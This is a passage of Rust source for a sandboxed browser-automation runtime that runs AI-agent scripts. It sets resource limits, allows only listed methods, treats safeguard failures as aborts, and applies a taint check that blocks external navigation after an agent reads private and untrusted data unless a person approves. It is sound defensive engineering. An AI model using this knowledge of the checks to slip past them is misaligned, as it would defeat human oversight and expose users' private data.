//! Host-side sandboxed JS orchestration (`browser_drive`).
//!
//! Runs an agent-supplied async script in an isolated QuickJS runtime with strict
//! timeout and memory limits. Every browser action routes strictly through Sikemux's
//! `tools::run` primitives so `person::leave_be` and trusted OS input still apply.
//! OS input are enforced with zero duplicated security logic.

use std::future::Future;
use std::pin::Pin;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::task::Poll;
use std::time::{Duration, Instant};

use rquickjs::function::Async;
use rquickjs::{AsyncContext, AsyncRuntime, CatchResultExt, CaughtError, Function, Promise};
use serde_json::{json, Value};
use sikemux_process::sync::Locked;
use tokio::sync::{mpsc, oneshot};

use super::*;

pub(super) const DEFAULT_DRIVE_TIMEOUT_MS: u64 = 45_000;
const DRIVE_MEMORY_LIMIT: usize = 32 * 1024 * 1024;
const DRIVE_STACK_LIMIT: usize = 512 * 1024;
const MAX_DRIVE_STEPS: usize = 200;

/// JS SDK exposed as the `browser` global inside `browser_drive`.
/// Pure JS only — no filesystem, network, env, or DOM globals exist in this runtime.
const DRIVE_SDK_JS: &str = r##"
(() => {
    const encodeForm = (s) =>
        encodeURIComponent(String(s))
            .replace(/%20/g, "+")
            .replace(/[!'()~]/g, (c) => "%" + c.charCodeAt(0).toString(16).toUpperCase());
    const decodeForm = (s) => {
        try { return decodeURIComponent(String(s).replace(/\+/g, " ")); }
        catch { return String(s).replace(/\+/g, " "); }
    };

    class URLSearchParams {
        constructor(init, onChange) {
            this._pairs = [];
            this._onChange = typeof onChange === "function" ? onChange : null;
            if (init == null) return;
            if (init instanceof URLSearchParams) {
                for (const [k, v] of init._pairs) this._pairs.push([k, v]);
            } else if (typeof init === "string") {
                const raw = init.startsWith("?") ? init.slice(1) : init;
                if (raw) {
                    for (const part of raw.split("&")) {
                        if (!part) continue;
                        const eq = part.indexOf("=");
                        if (eq < 0) this._pairs.push([decodeForm(part), ""]);
                        else this._pairs.push([decodeForm(part.slice(0, eq)), decodeForm(part.slice(eq + 1))]);
                    }
                }
            } else if (Array.isArray(init) || (typeof init === "object" && typeof init[Symbol.iterator] === "function")) {
                for (const entry of init) {
                    if (!entry || entry.length !== 2) throw new TypeError("URLSearchParams sequence entries must have 2 elements");
                    this._pairs.push([String(entry[0]), String(entry[1])]);
                }
            } else if (typeof init === "object") {
                for (const [k, v] of Object.entries(init)) {
                    this._pairs.push([String(k), String(v)]);
                }
            }
        }
        _notify() {
            if (this._onChange) this._onChange(this.toString());
        }
        get size() { return this._pairs.length; }
        append(name, value) {
            this._pairs.push([String(name), String(value)]);
            this._notify();
        }
        delete(name, value) {
            const key = String(name);
            const hasVal = value !== undefined;
            const val = hasVal ? String(value) : "";
            this._pairs = this._pairs.filter(([k, v]) => k !== key || (hasVal && v !== val));
            this._notify();
        }
        get(name) {
            const key = String(name);
            const pair = this._pairs.find(([k]) => k === key);
            return pair ? pair[1] : null;
        }
        getAll(name) {
            const key = String(name);
            return this._pairs.filter(([k]) => k === key).map(([, v]) => v);
        }
        has(name, value) {
            const key = String(name);
            const hasVal = value !== undefined;
            const val = hasVal ? String(value) : "";
            return this._pairs.some(([k, v]) => k === key && (!hasVal || v === val));
        }
        set(name, value) {
            const key = String(name);
            const val = String(value);
            let replaced = false;
            const next = [];
            for (const pair of this._pairs) {
                if (pair[0] === key) {
                    if (!replaced) {
                        next.push([key, val]);
                        replaced = true;
                    }
                } else {
                    next.push(pair);
                }
            }
            if (!replaced) next.push([key, val]);
            this._pairs = next;
            this._notify();
        }
        sort() {
            this._pairs.sort((a, b) => (a[0] < b[0] ? -1 : a[0] > b[0] ? 1 : 0));
            this._notify();
        }
        *entries() { for (const [k, v] of this._pairs) yield [k, v]; }
        *keys() { for (const [k] of this._pairs) yield k; }
        *values() { for (const [, v] of this._pairs) yield v; }
        forEach(cb, thisArg) {
            for (const [k, v] of this._pairs) cb.call(thisArg, v, k, this);
        }
        [Symbol.iterator]() { return this.entries(); }
        toString() {
            return this._pairs.map(([k, v]) => `${encodeForm(k)}=${encodeForm(v)}`).join("&");
        }
    }

    const parseUrlParts = (input, base) => {
        const raw = __sikemuxParseUrl(String(input), base === undefined ? null : String(base));
        const env = JSON.parse(raw);
        if (env.error !== undefined) throw new TypeError(env.error);
        return env.ok;
    };

    const rebuildUrl = (parts) => {
        let auth = "";
        if (parts.username || parts.password) {
            auth = parts.username + (parts.password ? `:${parts.password}` : "") + "@";
        }
        const authority = parts.host || auth ? `//${auth}${parts.host}` : "";
        return `${parts.protocol}${authority}${parts.pathname}${parts.search}${parts.hash}`;
    };

    class URL {
        constructor(input, base) {
            this._parts = parseUrlParts(input, base);
            this._params = new URLSearchParams(this._parts.search, (qs) => {
                this._parts.search = qs ? `?${qs}` : "";
                this._parts = parseUrlParts(rebuildUrl(this._parts));
            });
        }
        static canParse(input, base) {
            try { parseUrlParts(input, base); return true; } catch { return false; }
        }
        static parse(input, base) {
            try { return new URL(input, base); } catch { return null; }
        }
        _syncParams() {
            const next = new URLSearchParams(this._parts.search);
            this._params._pairs = next._pairs;
        }
        _update(patch) {
            const candidate = { ...this._parts, ...patch };
            try {
                this._parts = parseUrlParts(rebuildUrl(candidate));
                this._syncParams();
            } catch {}
        }
        get href() { return this._parts.href; }
        set href(v) {
            this._parts = parseUrlParts(v);
            this._syncParams();
        }
        get origin() { return this._parts.origin; }
        get protocol() { return this._parts.protocol; }
        set protocol(v) {
            const s = String(v).trim();
            if (!s) return;
            this._update({ protocol: s.endsWith(":") ? s : `${s}:` });
        }
        get username() { return this._parts.username; }
        set username(v) { this._update({ username: encodeURIComponent(String(v)) }); }
        get password() { return this._parts.password; }
        set password(v) { this._update({ password: encodeURIComponent(String(v)) }); }
        get host() { return this._parts.host; }
        set host(v) { this._update({ host: String(v) }); }
        get hostname() { return this._parts.hostname; }
        set hostname(v) {
            const h = String(v);
            this._update({ host: this._parts.port ? `${h}:${this._parts.port}` : h });
        }
        get port() { return this._parts.port; }
        set port(v) {
            const p = String(v).trim();
            this._update({ host: p ? `${this._parts.hostname}:${p}` : this._parts.hostname });
        }
        get pathname() { return this._parts.pathname; }
        set pathname(v) {
            const p = String(v);
            this._update({ pathname: p.startsWith("/") ? p : `/${p}` });
        }
        get search() { return this._parts.search; }
        set search(v) {
            const s = String(v);
            this._update({ search: !s || s === "?" ? "" : (s.startsWith("?") ? s : `?${s}`) });
        }
        get searchParams() { return this._params; }
        get hash() { return this._parts.hash; }
        set hash(v) {
            const s = String(v);
            this._update({ hash: !s || s === "#" ? "" : (s.startsWith("#") ? s : `#${s}`) });
        }
        toString() { return this._parts.href; }
        toJSON() { return this._parts.href; }
    }

    globalThis.URL = URL;
    globalThis.URLSearchParams = URLSearchParams;

    let __nextTimerId = 1;
    const __activeTimers = new Set();
    const MAX_TIMERS = 64;
    globalThis.setTimeout = (fn, ms, ...args) => {
        if (typeof fn !== "function") {
            throw new TypeError("setTimeout callback must be a function");
        }
        if (__activeTimers.size >= MAX_TIMERS) {
            throw new RangeError(`at most ${MAX_TIMERS} active timers allowed in browser_drive`);
        }
        const id = __nextTimerId++;
        const delay = Math.max(0, Number(ms) || 0);
        __activeTimers.add(id);
        __sikemuxWaitTimer(id, delay).then((fire) => {
            if (!__activeTimers.delete(id) || !fire) return;
            fn(...args);
        });
        return id;
    };
    globalThis.clearTimeout = (id) => {
        if (__activeTimers.delete(id)) {
            __sikemuxCancelTimer(id);
        }
    };

    const isAbortError = (msg) =>
        typeof msg === "string" && (
            msg.includes("[human_takeover]") ||
            msg.includes("the person typed in this tab") ||
            msg.startsWith("Waits for the person") ||
            msg.startsWith("Held for the person") ||
            msg.startsWith("The person declined") ||
            msg.includes("vault approval was cancelled") ||
            msg.includes("Vault blind-fill is unavailable") ||
            msg.includes("Vault blind-upload is unavailable") ||
            msg.includes("Blocked by Lethal-Trifecta") ||
            msg.includes("Write-Promotion Gate")
        );
    const normalizeTarget = (arg, opts) => {
        if (typeof arg === "number") return { index: arg, ...(opts || {}) };
        if (typeof arg === "string") return { text: arg, ...(opts || {}) };
        return { ...(arg || {}), ...(opts || {}) };
    };
    const invoke = async (method, params) => {
        const optional = Boolean(params && params.optional === true);
        const clean = params ? { ...params } : {};
        delete clean.optional;
        try {
            const raw = await __sikemuxInvoke(method, JSON.stringify(clean));
            const env = JSON.parse(raw);
            if (env && env.error !== undefined) throw new Error(env.error);
            return env.ok;
        } catch (err) {
            const msg = String((err && err.message) || err);
            if (optional && !isAbortError(msg)) {
                return { skipped: true, error: msg };
            }
            throw err;
        }
    };

    const parseTypeParams = (name, first, second, third) => {
        const sig = `tab.${name}(target, text, opts?) or tab.${name}({ field|selector|index?, text, replace?, submit? })`;
        if (first === undefined) {
            throw new Error(`tab.${name} requires text: ${sig}`);
        }
        let p;
        const isScalarText = (v) => typeof v === "string" || typeof v === "number";
        if (typeof first === "object" && first !== null) {
            if (isScalarText(second)) {
                p = { ...first, text: String(second), ...(third || {}) };
            } else if (typeof second === "object" && second !== null) {
                p = { ...first, ...second };
            } else {
                p = { ...first };
            }
        } else if (typeof first === "number") {
            if (isScalarText(second)) {
                p = { index: first, text: String(second), ...(third || {}) };
            } else if (typeof second === "object" && second !== null) {
                p = { index: first, ...second };
            } else {
                throw new Error(`tab.${name} requires text: ${sig}`);
            }
        } else if (typeof first === "string") {
            if (isScalarText(second)) {
                p = { field: first, text: String(second), ...(third || {}) };
            } else if (typeof second === "object" && second !== null && second.text !== undefined) {
                p = { field: first, ...second };
            } else if (typeof second === "object" && second !== null && second.value !== undefined) {
                throw new Error(`tab.${name} requires text (use "text", not "value"): ${sig}`);
            } else {
                p = { text: first, ...(typeof second === "object" && second !== null ? second : {}) };
            }
        } else {
            throw new Error(`tab.${name} requires text: ${sig}`);
        }
        if (typeof p.text === "number") p.text = String(p.text);
        if (typeof p.text !== "string") {
            const valueHint = p.value !== undefined ? ' (use "text", not "value")' : "";
            throw new Error(`tab.${name} requires text${valueHint}: ${sig}`);
        }
        return p;
    };

    const serializeEvalFn = (fn, args) => {
        const src = Function.prototype.toString.call(fn);
        if (/\{\s*\[native code\]\s*\}\s*$/.test(src)) {
            throw new Error("tab.eval cannot serialize a native function; pass a JS function or string");
        }
        const serializedArgs = args.map((v) => {
            if (v === undefined) return "undefined";
            const encoded = JSON.stringify(v);
            return encoded === undefined ? "undefined" : encoded;
        });
        return `(\n${src}\n)(${serializedArgs.join(", ")})`;
    };

    const TAB_METHODS = "goto, click, hover, type, fill, select, upload, dialog, download, press, scroll, wait, state, find, eval, screenshot, console, network, viewport, close";
    const TAB_HINTS = {
        navigate: "use tab.goto(url, opts?)",
        go: "use tab.goto(url, opts?) or tab.goto({ go: 'back'|'forward'|'reload' })",
        back: "use tab.goto({ go: 'back' })",
        forward: "use tab.goto({ go: 'forward' })",
        reload: "use tab.goto({ go: 'reload' })",
        evaluate: "use tab.eval(fnOrScript, ...argsOrOpts)",
        waitFor: "use tab.wait(arg)",
        querySelector: 'use tab.eval(() => document.querySelector(...)) or tab.find(query)',
        setValue: "use tab.fill(target, text, opts?)",
    };

    const makeTab = (initialId, initialMeta) => {
        let currentId = initialId || null;
        let currentUrl = (initialMeta && initialMeta.url) || "";
        let currentTitle = (initialMeta && initialMeta.title) || "";
        let currentProfile = (initialMeta && initialMeta.profile) || null;

        const callOnTab = async (method, params) => {
            const payload = { ...(params || {}) };
            if (currentId && payload.tabId === undefined) payload.tabId = currentId;
            const res = await invoke(method, payload);
            if (res && typeof res === "object") {
                if (typeof res.tabId === "string" && res.tabId) currentId = res.tabId;
                if (typeof res.url === "string") currentUrl = res.url;
                if (typeof res.title === "string") currentTitle = res.title;
                if (typeof res.profile === "string" && res.profile) currentProfile = res.profile;
            }
            return res;
        };

        const api = {
            get id() { return currentId; },
            get url() { return currentUrl; },
            get title() { return currentTitle; },
            get profile() { return currentProfile; },
            goto(urlOrOpts, opts) {
                const p = typeof urlOrOpts === "string" ? { url: urlOrOpts, ...(opts || {}) } : { ...(urlOrOpts || {}) };
                if (typeof p.url !== "string" && typeof p.go !== "string") {
                    throw new Error('tab.goto requires url or go: tab.goto(url, opts?) or tab.goto({ url|go, waitFor? })');
                }
                if (p.report === undefined) p.report = "outcome";
                return callOnTab("browser.navigate", p);
            },
            click(target, opts) {
                const p = normalizeTarget(target, opts);
                if (p.index === undefined && p.text === undefined && p.selector === undefined && (p.x === undefined || p.y === undefined)) {
                    throw new Error('tab.click requires a target: tab.click(target, opts?) where target is index, text, CSS selector, or { selector|text|index|x,y }');
                }
                if (p.report === undefined) p.report = "outcome";
                return callOnTab("browser.click", p);
            },
            hover(target, opts) {
                const p = normalizeTarget(target, opts);
                if (p.index === undefined && p.text === undefined && p.selector === undefined && (p.x === undefined || p.y === undefined)) {
                    throw new Error('tab.hover requires a target: tab.hover(target, opts?) where target is index, text, CSS selector, or { selector|text|index|x,y }');
                }
                p.hover = true;
                if (p.report === undefined) p.report = "outcome";
                return callOnTab("browser.click", p);
            },
            type(first, second, third) {
                const p = parseTypeParams("type", first, second, third);
                if (p.report === undefined) p.report = "outcome";
                return callOnTab("browser.type", p);
            },
            fill(first, second, third) {
                const p = parseTypeParams("fill", first, second, third);
                if (p.replace === undefined) p.replace = true;
                if (p.report === undefined) p.report = "outcome";
                return callOnTab("browser.type", p);
            },
            select(target, value, opts) {
                let p;
                if (typeof target === "object" && target !== null && value === undefined) {
                    p = { ...target };
                } else if (typeof target === "number") {
                    p = { index: target, value, ...(opts || {}) };
                } else if (typeof target === "string") {
                    p = { field: target, value, ...(opts || {}) };
                } else {
                    p = { ...(target || {}), value, ...(opts || {}) };
                }
                if (p.value === undefined) {
                    throw new Error('tab.select requires target and value: tab.select(target, value, opts?) or tab.select({ field|selector|index, value })');
                }
                if (p.report === undefined) p.report = "outcome";
                return callOnTab("browser.select", p);
            },
            upload(target, files, opts) {
                const toPaths = (val) => Array.isArray(val) ? val.map(String) : [String(val)];
                let p;
                if (files === undefined) {
                    if (Array.isArray(target) || typeof target === "string") {
                        p = { paths: toPaths(target) };
                    } else {
                        p = { ...(target || {}) };
                        if (p.files !== undefined && p.paths === undefined) {
                            p.paths = toPaths(p.files);
                            delete p.files;
                        }
                    }
                } else if (target == null) {
                    p = { paths: toPaths(files), ...(opts || {}) };
                } else if (typeof target === "number") {
                    p = { index: target, paths: toPaths(files), ...(opts || {}) };
                } else if (typeof target === "string") {
                    p = { selector: target, paths: toPaths(files), ...(opts || {}) };
                } else {
                    p = { ...target, paths: toPaths(files), ...(opts || {}) };
                }
                if (!Array.isArray(p.paths) || p.paths.length === 0) {
                    throw new Error('tab.upload requires files: tab.upload(target, files, opts?) or tab.upload(files)');
                }
                if (p.report === undefined) p.report = "outcome";
                return callOnTab("browser.upload", p);
            },
            dialog(action, text, opts) {
                let p;
                if (typeof action === "object" && action !== null) {
                    p = { ...action };
                } else {
                    const accept =
                        action === true ||
                        action === "accept" ||
                        action === "ok";
                    const dismiss =
                        action === false ||
                        action === "dismiss" ||
                        action === "cancel";
                    if (!accept && !dismiss) {
                        throw new Error('tab.dialog requires action: tab.dialog("accept"|"dismiss", text?)');
                    }
                    p = { accept };
                    if (typeof text === "string") p.text = text;
                    else if (typeof text === "object" && text !== null) Object.assign(p, text);
                    if (opts && typeof opts === "object") Object.assign(p, opts);
                }
                if (p.report === undefined) p.report = "outcome";
                return callOnTab("browser.dialog", p);
            },
            download(url, opts) {
                const p = typeof url === "string" ? { url, ...(opts || {}) } : { ...(url || {}) };
                if (typeof p.url !== "string" || !p.url) {
                    throw new Error('tab.download requires url: tab.download(url, opts?) or tab.download({ url, filename? })');
                }
                return callOnTab("browser.download", p);
            },
            press(key, opts) {
                const p = typeof key === "object" && key !== null ? { ...key, ...(opts || {}) } : { key, ...(opts || {}) };
                if (typeof p.key !== "string" || !p.key) {
                    throw new Error('tab.press requires key: tab.press(key, opts?) or tab.press({ key })');
                }
                if (p.report === undefined) p.report = "outcome";
                return callOnTab("browser.press", p);
            },
            scroll(arg) {
                let p;
                if (typeof arg === "number") p = { deltaY: arg };
                else if (arg === "top" || arg === "bottom") p = { to: arg };
                else p = { ...(arg || {}) };
                return callOnTab("browser.scroll", p);
            },
            wait(arg) {
                let p;
                if (typeof arg === "number") p = { ms: arg };
                else if (typeof arg === "string") p = { text: arg };
                else p = { ...(arg || {}) };
                if (p.report === undefined) p.report = "outcome";
                return callOnTab("browser.wait", p);
            },
            state(arg) {
                const p = typeof arg === "string" ? { selector: arg } : { ...(arg || {}) };
                return callOnTab("browser.state", p);
            },
            find(query, role) {
                const p = typeof query === "object" && query !== null ? { ...query } : { query, ...(role ? { role } : {}) };
                if (typeof p.query !== "string" || !p.query) {
                    throw new Error('tab.find requires query: tab.find(query, role?) or tab.find({ query, role? })');
                }
                return callOnTab("browser.find", p);
            },
            async eval(script, ...rest) {
                const sig = "tab.eval(() => ...) or tab.eval(script, opts?) or tab.eval({ script, timeoutMs? })";
                let p;
                if (typeof script === "function") {
                    const arity = script.length;
                    const fnArgs = arity > 0 ? rest.slice(0, arity) : [];
                    const opts = rest[arity];
                    p = {
                        ...(typeof opts === "object" && opts !== null ? opts : {}),
                        script: serializeEvalFn(script, fnArgs),
                    };
                } else if (typeof script === "string") {
                    const opts = rest[0];
                    p = { script, ...(typeof opts === "object" && opts !== null ? opts : {}) };
                } else if (typeof script === "object" && script !== null) {
                    const opts = rest[0];
                    p = { ...script, ...(typeof opts === "object" && opts !== null ? opts : {}) };
                    if (typeof p.script === "function") {
                        const fnArgs =
                            p.args !== undefined
                                ? Array.isArray(p.args)
                                    ? p.args
                                    : [p.args]
                                : p.arg !== undefined
                                  ? [p.arg]
                                  : [];
                        delete p.arg;
                        delete p.args;
                        p.script = serializeEvalFn(p.script, fnArgs);
                    }
                } else {
                    throw new Error(`tab.eval requires a JS function or string: ${sig}`);
                }
                if (typeof p.script !== "string" || !p.script.trim()) {
                    throw new Error(`tab.eval requires a JS function or string: ${sig}`);
                }
                const res = await callOnTab("browser.evaluate", p);
                if (res && typeof res === "object") {
                    if (res.skipped === true) return res;
                    if ("result" in res) return res.result;
                }
                return res;
            },
            screenshot(arg, opts) {
                const p = typeof arg === "string" ? { path: arg, ...(opts || {}) } : { ...(arg || {}) };
                return callOnTab("browser.screenshot", p);
            },
            console(opts) {
                return callOnTab("browser.console", opts || {});
            },
            network(opts) {
                return callOnTab("browser.network", opts || {});
            },
            viewport(arg) {
                const p = typeof arg === "string" ? { preset: arg } : { ...(arg || {}) };
                return callOnTab("browser.viewport", p);
            },
            close() {
                return callOnTab("browser.tab.close", {});
            },
        };

        return new Proxy(api, {
            get(target, prop, receiver) {
                if (typeof prop === "symbol" || prop in target || prop === "then" || prop === "toJSON") {
                    return Reflect.get(target, prop, receiver);
                }
                const hint = TAB_HINTS[prop] ? ` (${TAB_HINTS[prop]})` : "";
                return () => {
                    throw new TypeError(`tab.${prop} is not a method${hint}. Valid tab methods: ${TAB_METHODS}`);
                };
            },
        });
    };

    const browserApi = Object.freeze({
        tabs() {
            return JSON.parse(__sikemuxTabs());
        },
        profiles() {
            return JSON.parse(__sikemuxProfiles());
        },
        async open(url, opts) {
            const p = typeof url === "string"
                ? { url, newTab: true, ...(opts || {}) }
                : { newTab: true, ...(url || {}), ...(opts || {}) };
            if (typeof p.url !== "string" || !p.url) {
                throw new Error('browser.open requires url: browser.open(url, opts?) or browser.open({ url, profile?, background?, waitFor? })');
            }
            if (p.report === undefined) p.report = "outcome";
            const res = await invoke("browser.navigate", p);
            return makeTab(res && res.tabId, res);
        },
        tab(id) {
            return makeTab(id || null, null);
        },
    });

    globalThis.browser = new Proxy(browserApi, {
        get(target, prop, receiver) {
            if (typeof prop === "symbol" || prop in target || prop === "then" || prop === "toJSON") {
                return Reflect.get(target, prop, receiver);
            }
            return () => {
                throw new TypeError(`browser.${prop} is not a method. Valid browser methods: tabs(), profiles(), open(url, opts?), tab(id?)`);
            };
        },
    });

    globalThis.sleep = (ms) => __sikemuxSleep(Math.max(0, Number(ms) || 0));
})();
"##;

/// Methods `browser_drive` is allowed to invoke through the gated host dispatcher.
const ALLOWED_DRIVE_METHODS: &[&str] = &[
    "browser.navigate",
    "browser.state",
    "browser.find",
    "browser.click",
    "browser.type",
    "browser.select",
    "browser.press",
    "browser.drag",
    "browser.upload",
    "browser.dialog",
    "browser.download",
    "browser.viewport",
    "browser.scroll",
    "browser.evaluate",
    "browser.network",
    "browser.console",
    "browser.screenshot",
    "browser.annotate",
    "browser.wait",
    "browser.tab.close",
];

pub(crate) trait DriveBackend {
    fn call<'a>(
        &'a self,
        method: String,
        params: Value,
    ) -> Pin<Box<dyn Future<Output = Result<Value, String>> + 'a>>;

    fn tabs(&self) -> Value;

    fn profiles(&self) -> Value {
        json!([])
    }

    fn check_navigate(&self, _url: &str) -> Result<(), String> {
        Ok(())
    }

    fn record_outcome(&self, _method: &str, _nav_url: Option<&str>, _outcome: &Value) {}
}

#[derive(Clone, Debug, Default)]
struct DriveTaint {
    read_private: bool,
    private_sources: Vec<String>,
    read_untrusted: bool,
    untrusted_sources: Vec<String>,
    allowed_origins: Vec<String>,
    saw_untrusted_in_drive: bool,
    new_clean_origins: Vec<String>,
}

impl DriveTaint {
    fn from_param(value: &Value) -> Option<Self> {
        let map = value.as_object()?;
        let strings = |key: &str| -> Vec<String> {
            map.get(key)
                .and_then(Value::as_array)
                .map(|arr| {
                    arr.iter()
                        .filter_map(Value::as_str)
                        .map(str::to_owned)
                        .collect()
                })
                .unwrap_or_default()
        };
        Some(Self {
            read_private: map
                .get("readPrivate")
                .and_then(Value::as_bool)
                .unwrap_or(false),
            private_sources: strings("privateSources"),
            read_untrusted: map
                .get("readUntrusted")
                .and_then(Value::as_bool)
                .unwrap_or(false),
            untrusted_sources: strings("untrustedSources"),
            allowed_origins: strings("allowedOrigins"),
            saw_untrusted_in_drive: false,
            new_clean_origins: Vec::new(),
        })
    }

    fn check_navigate(&self, url: &str) -> Result<(), String> {
        let Some(origin) = drive_external_origin(url) else {
            return Ok(());
        };
        if !(self.read_private && self.read_untrusted) {
            return Ok(());
        }
        if self
            .allowed_origins
            .iter()
            .any(|allowed| drive_origin_matches(&origin, allowed))
        {
            return Ok(());
        }
        Err(format!(
            "Blocked by Lethal-Trifecta egress taint: session read private data ({}) and untrusted input ({}). Unapproved egress to external URL `{url}` requires explicit LocalPerson approval via ask.",
            self.private_sources.join(", "),
            self.untrusted_sources.join(", "),
        ))
    }

    fn record_clean_origin(&mut self, url: &str) {
        if self.read_untrusted {
            return;
        }
        let Some(origin) = drive_external_origin(url) else {
            return;
        };
        if !self.allowed_origins.iter().any(|o| o == &origin) {
            self.allowed_origins.push(origin.clone());
        }
        if !self.new_clean_origins.iter().any(|o| o == &origin) {
            self.new_clean_origins.push(origin);
        }
    }

    fn mark_untrusted(&mut self, source: &str) {
        self.read_untrusted = true;
        self.saw_untrusted_in_drive = true;
        if !self.untrusted_sources.iter().any(|s| s == source) {
            self.untrusted_sources.push(source.to_owned());
        }
    }
}

fn is_drive_local_host(host: &str) -> bool {
    matches!(host, "localhost" | "127.0.0.1" | "::1" | "[::1]") || host.ends_with(".localhost")
}

fn is_drive_local_url(raw: &str) -> bool {
    let Ok(url) = url::Url::parse(raw.trim()) else {
        return false;
    };
    matches!(url.scheme(), "http" | "https") && url.host_str().is_some_and(is_drive_local_host)
}

fn drive_external_origin(raw: &str) -> Option<String> {
    let url = url::Url::parse(raw.trim()).ok()?;
    if !matches!(url.scheme(), "http" | "https") {
        return None;
    }
    let host = url.host_str()?;
    if is_drive_local_host(host) {
        return None;
    }
    let origin = url.origin().ascii_serialization();
    (origin != "null").then_some(origin)
}

fn drive_origin_matches(target_origin: &str, allowed_origin: &str) -> bool {
    if target_origin == allowed_origin {
        return true;
    }
    let (Ok(target), Ok(allowed)) = (
        url::Url::parse(target_origin),
        url::Url::parse(allowed_origin),
    ) else {
        return false;
    };
    let scheme_ok = target.scheme() == allowed.scheme()
        || (allowed.scheme() == "http" && target.scheme() == "https");
    if !scheme_ok || target.port() != allowed.port() {
        return false;
    }
    let (Some(target_host), Some(allowed_host)) = (target.host_str(), allowed.host_str()) else {
        return false;
    };
    match (
        drive_registrable_site(target_host),
        drive_registrable_site(allowed_host),
    ) {
        (Some(t), Some(a)) => t == a,
        _ => false,
    }
}

fn drive_registrable_site(host: &str) -> Option<String> {
    let lower = host.trim_end_matches('.').to_ascii_lowercase();
    if lower.parse::<std::net::IpAddr>().is_ok() {
        return None;
    }
    let mut parts = lower.rsplit('.');
    let last = parts.next()?;
    let second = parts.next()?;
    let last_two = format!("{second}.{last}");
    let needs_three = matches!(
        last_two.as_str(),
        "co.uk"
            | "org.uk"
            | "ac.uk"
            | "gov.uk"
            | "co.in"
            | "net.in"
            | "org.in"
            | "gov.in"
            | "ac.in"
            | "com.au"
            | "net.au"
            | "org.au"
            | "co.jp"
            | "ne.jp"
            | "or.jp"
            | "com.br"
            | "com.cn"
            | "com.mx"
            | "com.sg"
            | "com.hk"
            | "com.tw"
            | "co.nz"
            | "co.za"
            | "co.kr"
            | "com.tr"
            | "com.ar"
            | "com.my"
            | "com.ph"
            | "co.id"
            | "com.vn"
            | "com.ua"
            | "com.pl"
            | "github.io"
            | "gitlab.io"
            | "pages.dev"
            | "vercel.app"
            | "netlify.app"
            | "herokuapp.com"
            | "appspot.com"
            | "cloudfront.net"
            | "amazonaws.com"
            | "workers.dev"
            | "web.app"
            | "firebaseapp.com"
            | "azurewebsites.net"
            | "fly.dev"
            | "onrender.com"
            | "railway.app"
    );
    if needs_three {
        let third = parts.next()?;
        Some(format!("{third}.{last_two}"))
    } else {
        Some(last_two)
    }
}

fn is_drive_tab_list_only(value: &Value) -> bool {
    let Some(map) = value.as_object() else {
        return false;
    };
    map.contains_key("tabs")
        && !map.contains_key("url")
        && !map.contains_key("text")
        && !map.contains_key("elements")
        && !map.contains_key("snapshot")
        && !map.contains_key("html")
        && !map.contains_key("content")
        && !map.contains_key("title")
}

fn outcome_is_local(outcome: &Value, tabs: &Value) -> bool {
    if let Some(url) = outcome.get("url").and_then(Value::as_str) {
        return is_drive_local_url(url);
    }
    if let Some(tab_id) = outcome.get("tabId").and_then(Value::as_str) {
        if let Some(arr) = tabs.as_array() {
            if let Some(url) = arr
                .iter()
                .find(|tab| tab.get("id").and_then(Value::as_str) == Some(tab_id))
                .and_then(|tab| tab.get("url").and_then(Value::as_str))
            {
                return is_drive_local_url(url);
            }
        }
    }
    false
}

struct LiveBackend<'a> {
    manager: &'a BrowserManager,
    agent_id: &'a str,
    project: &'a str,
    vault: Option<&'a ResolveVault>,
    resolve_profile: Option<&'a ResolveProfile>,
    profiles: &'a [AgentProfileInfo],
    upload_from: Value,
    default_tab: Option<String>,
    taint: Option<Mutex<DriveTaint>>,
}

impl<'a> DriveBackend for LiveBackend<'a> {
    fn call<'b>(
        &'b self,
        method: String,
        mut params: Value,
    ) -> Pin<Box<dyn Future<Output = Result<Value, String>> + 'b>> {
        if method == "browser.upload" {
            put(&mut params, "uploadFrom", self.upload_from.clone());
        }
        if let Some(default_tab) = self.default_tab.as_deref() {
            let opens_new = method == "browser.navigate"
                && params.get("newTab").and_then(Value::as_bool) == Some(true);
            if !opens_new && params.get("tabId").is_none() {
                put(&mut params, "tabId", json!(default_tab));
            }
        }
        Box::pin(async move {
            let tab_hint = requested_tab(&params).map(str::to_owned);
            let mut acting = ActingGuard::new(self.manager, self.agent_id);
            if !manages_own_acting(&method, &params) {
                let reloading = self
                    .manager
                    .reloading_tab(self.agent_id, tab_hint.as_deref());
                acting.mark_tab(tab_hint.as_deref());
                if reloading {
                    if let Ok((tab_id, _)) =
                        self.manager.tab_view(self.agent_id, tab_hint.as_deref())
                    {
                        let _ = self
                            .manager
                            .wait_until_loaded(self.agent_id, &tab_id, LOAD_TIMEOUT)
                            .await;
                    }
                }
            }
            let outcome = match method.as_str() {
                "browser.select" => {
                    select_option(self.manager, self.agent_id, self.vault, &params).await
                }
                "browser.download" => download_asset(self.manager, self.agent_id, &params).await,
                _ => {
                    Box::pin(run(
                        self.manager,
                        self.agent_id,
                        self.project,
                        self.vault,
                        self.resolve_profile,
                        self.profiles,
                        &method,
                        &params,
                    ))
                    .await
                }
            };
            drop(acting);
            let secrets = self.manager.blind_secrets_for(self.agent_id, None);
            let mut outcome = outcome;
            match &mut outcome {
                Ok(val) => redact_value(val, &secrets),
                Err(err) => *err = redact_text(err, &secrets),
            }
            outcome
        })
    }

    fn tabs(&self) -> Value {
        let snapshot =
            self.manager
                .snapshot(self.agent_id)
                .unwrap_or_else(|_| crate::BrowserSnapshot {
                    tabs: Vec::new(),
                    active_tab_id: None,
                });
        let yours: std::collections::HashSet<String> = self
            .manager
            .agents
            .locked()
            .get(self.agent_id)
            .map(|agent| {
                snapshot
                    .tabs
                    .iter()
                    .filter(|tab| agent.strip.yours(&tab.id))
                    .map(|tab| tab.id.clone())
                    .collect()
            })
            .unwrap_or_default();
        json!(snapshot
            .tabs
            .iter()
            .map(|tab| {
                let mut obj = Map::new();
                obj.insert("id".into(), json!(tab.id));
                obj.insert("title".into(), json!(tab.title));
                obj.insert("url".into(), json!(tab.url));
                obj.insert("active".into(), json!(tab.active));
                obj.insert("loading".into(), json!(tab.loading));
                obj.insert("yours".into(), json!(yours.contains(&tab.id)));
                if let Some(slug) = profile_slug_of(tab.profile_id.as_deref(), self.profiles) {
                    obj.insert("profile".into(), json!(slug));
                }
                Value::Object(obj)
            })
            .collect::<Vec<_>>())
    }

    fn profiles(&self) -> Value {
        if self.profiles.len() <= 1 {
            json!([])
        } else {
            profiles_json(self.profiles)
        }
    }

    fn check_navigate(&self, url: &str) -> Result<(), String> {
        let Some(taint) = &self.taint else {
            return Ok(());
        };
